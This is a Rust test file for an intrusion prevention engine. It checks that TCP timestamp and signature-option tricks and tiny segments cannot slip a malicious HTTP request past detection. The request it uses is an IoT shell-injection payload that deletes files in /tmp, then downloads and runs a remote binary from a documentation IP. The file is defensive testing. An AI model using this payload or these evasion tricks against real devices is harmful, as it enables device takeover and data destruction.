//! Clock values and signatures decide what a receiver reads. All data is generated and harmless.
use karamazov_ips::engine::{Engine, Settings, Verdict};
use karamazov_ips::packet::{intact, into_reset, ACK, SYN};
use karamazov_ips::rules::{Loaded, Net};

const RULES: &str = include_str!("../../../../openwrt/karamazov-ips/files/ips.rules");
const REQUEST: &[u8] = b"GET /shell?cd+/tmp;rm+-rf+*;wget+http://198.51.100.9/jaws;sh+/tmp/jaws HTTP/1.1\r\n\
    Host: d.example\r\n\r\n";
const SIZE: usize = 7;

struct Lab {
    engine: Engine,
    now: u64,
    /// The connection comes from inside.
    outward: bool,
    alerts: usize,
    dropped: usize,
}

impl Lab {
    fn new(prevent: bool, outward: bool) -> Lab {
        let mut loaded = Loaded::default();
        loaded.add(RULES, 1000);
        let settings = Settings {
            prevent,
            home: vec![Net::parse("192.168.0.0/16").unwrap()],
            max_flows: 4096,
            max_held: 4 << 20,
            spared: Vec::new(),
        };
        Lab {
            engine: Engine::new(loaded.rules, settings),
            now: 1000,
            outward,
            alerts: 0,
            dropped: 0,
        }
    }

    fn packet(&mut self, reply: bool, seq: u32, flags: u8, options: &[u8], data: &[u8]) {
        self.now += 2;
        let (outside, inside) = ([203, 0, 113, 5], [192, 168, 1, 10]);
        let (client, server) = if self.outward {
            (inside, outside)
        } else {
            (outside, inside)
        };
        let ends = [(client, 4000u16), (server, 80u16)];
        let (from, to) = (ends[usize::from(reply)], ends[usize::from(!reply)]);
        let ack = if reply { 1000 } else { 5000u32 };
        let mut p = vec![0x45, 0];
        p.extend(((40 + options.len() + data.len()) as u16).to_be_bytes());
        p.extend([0, 0, 0, 0, 64, 6, 0, 0]);
        p.extend(from.0);
        p.extend(to.0);
        p.extend(from.1.to_be_bytes());
        p.extend(to.1.to_be_bytes());
        p.extend(seq.to_be_bytes());
        p.extend(ack.to_be_bytes());
        p.extend([(5 + options.len() as u8 / 4) << 4, flags, 4, 0, 0, 0, 0, 0]);
        p.extend(options);
        p.extend(data);
        let mut alerts = Vec::new();
        let verdict = self.engine.packet(&p, reply, self.now, &mut alerts);
        self.alerts += alerts.len();
        self.dropped += usize::from(verdict == Verdict::Drop);
    }

    fn open(&mut self, options: &[u8]) {
        self.packet(true, 4999, SYN | ACK, options, b"");
        self.packet(false, 1000, ACK, options, b"");
    }

    /// The request in small pieces, each with the options that `with` gives for its number.
    fn request(&mut self, with: impl Fn(u32) -> Vec<u8>) {
        for (i, piece) in REQUEST.chunks(SIZE).enumerate() {
            let at = 1000 + (i * SIZE) as u32;
            self.packet(false, at, ACK, &with(i as u32), piece);
        }
    }
}

fn clock(value: u32) -> Vec<u8> {
    let mut o = vec![1, 1, 8, 10];
    o.extend(value.to_be_bytes());
    o.extend(value.to_be_bytes());
    o
}

fn signature() -> Vec<u8> {
    let mut o = vec![1, 1, 19, 18];
    o.extend([7; 16]);
    o
}

/// The request reaches the device, so there must be an alert, or in prevent it must be held back.
fn seen(name: &str, deliver: impl Fn(&mut Lab)) {
    for prevent in [false, true] {
        let mut lab = Lab::new(prevent, false);
        deliver(&mut lab);
        assert!(
            lab.alerts > 0 || (prevent && lab.dropped > 0),
            "{name}, prevent {prevent}"
        );
    }
}

#[test]
fn a_clock_does_not_hide_a_request() {
    seen("no clocks agreed, values that fall", |lab| {
        lab.open(b"");
        lab.request(|i| clock(9000 - 10 * i));
    });
    seen("one tick back, which Linux accepts", |lab| {
        lab.open(&clock(100));
        lab.request(|i| clock(if i == 0 { 101 } else { 100 }));
    });
    seen("a repeat from the future", |lab| {
        lab.open(&clock(100));
        lab.packet(false, 1000, ACK, &clock(101), &REQUEST[..SIZE]);
        lab.packet(false, 1000, ACK, &clock(101), &REQUEST[..2 * SIZE]);
        lab.packet(false, 1000, ACK, &clock(900_000), &REQUEST[..SIZE]);
        lab.request(|_| clock(102));
    });
    seen("an empty packet from the future, then old data", |lab| {
        lab.open(&clock(100));
        lab.packet(false, 1000, ACK, &clock(5000), b"");
        for i in 0..4 {
            lab.packet(false, 1000 + 1400 * i, ACK, &clock(4000), &[b'a'; 1400]);
        }
        lab.request(|_| clock(5001));
    });
}

#[test]
fn a_device_that_ignores_signatures_is_covered() {
    seen("signature", |lab| {
        lab.open(b"");
        lab.request(|_| signature());
    });
}

/// A device uses a port again for the same server, and the clock of the new connection begins lower. The program sees
/// no handshake of connections from inside.
#[test]
fn a_new_connection_with_the_same_ports_is_not_stopped() {
    let mut lab = Lab::new(true, true);
    for i in 0..5 {
        lab.packet(false, 1000 + 5 * i, ACK, &clock(900_000), b"hello");
    }
    lab.now += 30_000;
    for i in 0..5 {
        lab.packet(false, 800_000_000 + 5 * i, ACK, &clock(5000 + i), b"hello");
    }
    assert_eq!(lab.dropped, 0);
}

#[test]
fn a_damaged_packet_is_known() {
    // A reset is written with a right checksum, for both versions of IP. The last one has an odd length.
    let mut v4 = vec![
        0x45, 0, 0, 44, 0, 0, 0, 0, 64, 6, 0, 0, 203, 0, 113, 5, 192, 168, 1, 10,
    ];
    let mut v6 = vec![0x60, 0, 0, 0, 0, 24, 6, 64];
    v6.extend((0..32).map(|i| i * 7));
    for p in [&mut v4, &mut v6] {
        p.extend([
            0x20,
            1,
            0,
            80,
            1,
            2,
            3,
            4,
            5,
            6,
            7,
            8,
            5 << 4,
            ACK,
            4,
            0,
            0,
            0,
            0,
            0,
        ]);
        p.extend(b"abcd");
    }
    for p in [v4, v6] {
        assert!(!intact(&p, false) && !intact(&p, true));
        let good = into_reset(&p, 77).unwrap();
        assert!(intact(&good, false) && intact(&good, true));
        for at in good.len() - 20..good.len() {
            let mut bad = good.clone();
            bad[at] ^= 4;
            assert!(!intact(&bad, false), "byte {at}");
        }
        for end in 0..good.len() {
            intact(&good[..end], true);
        }
    }
    // UDP over IPv4 may leave the checksum out.
    let mut udp = vec![
        0x45, 0, 0, 31, 0, 0, 0, 0, 64, 17, 0, 0, 203, 0, 113, 5, 192, 168, 1, 10,
    ];
    udp.extend([0x20, 1, 0, 53, 0, 11, 0, 0, b'a', b'b', b'c']);
    assert!(intact(&udp, false));
    udp[27] = 1;
    assert!(!intact(&udp, false));
}
